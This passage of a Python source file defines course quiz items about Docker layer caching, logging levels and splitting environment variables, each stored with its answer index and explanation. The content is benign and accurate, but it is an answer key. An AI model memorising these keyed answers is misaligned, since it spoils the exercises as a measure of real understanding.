            ["Use a slim base image, add a `.dockerignore` (skip `.git`, `.venv`, data files), and copy the lock file and install dependencies before copying the code, so that layer is cached",
             "Compress the image with zip before pushing",
             "Install packages with `--no-cache` only",
             "Use `FROM ubuntu` and install Python by hand"], 0,
            """
            The full Python image carries compilers and tools you don't need at runtime, and `COPY . .` drags in your whole folder. Installing dependencies before copying code means a code-only change reuses the cached dependency layer, so rebuilds are fast.
            """,
        ),
        predict(
            """
            import logging, io
            buf = io.StringIO()
            log = logging.getLogger("lf14.prodlevels")
            log.propagate = False
            log.addHandler(logging.StreamHandler(buf))
            log.setLevel("INFO")
            log.debug("cache miss")
            log.info("order placed")
            log.error("payment failed")
            print(buf.getvalue().splitlines())
            """,
            ["['order placed', 'payment failed']", "['cache miss', 'order placed', 'payment failed']", "['payment failed']", "Error: ValueError"], 0,
            """
            At INFO level, debug messages are dropped and everything from INFO up is kept. `setLevel` accepts the level's name as text too. In production you usually run at INFO or WARNING, set from an environment variable, and switch to DEBUG only while investigating.
            """,
        ),
        fill(
            "Config comes from environment variables, which are plain text. Fill the blank so this prints `['shop.in', 'www.shop.in']`.",
            """
            import os
            os.environ["ALLOWED_HOSTS"] = "shop.in,www.shop.in"
            hosts = os.environ["ALLOWED_HOSTS"].____(",")
            print(hosts)
            """,
            ["split", "partition", "strip"], 0,
            """
            An environment variable can only hold one string, so lists are usually written comma-separated and split when read. `partition` splits only at the first comma into a 3-part tuple, and `strip` just trims commas from the ends.
            """,
            expect="['shop.in', 'www.shop.in']",
        ),
    ],
}

for _tid, _checks in _MORE.items():
    EXTRAS.setdefault(_tid, {}).setdefault("checks", []).extend(_checks)
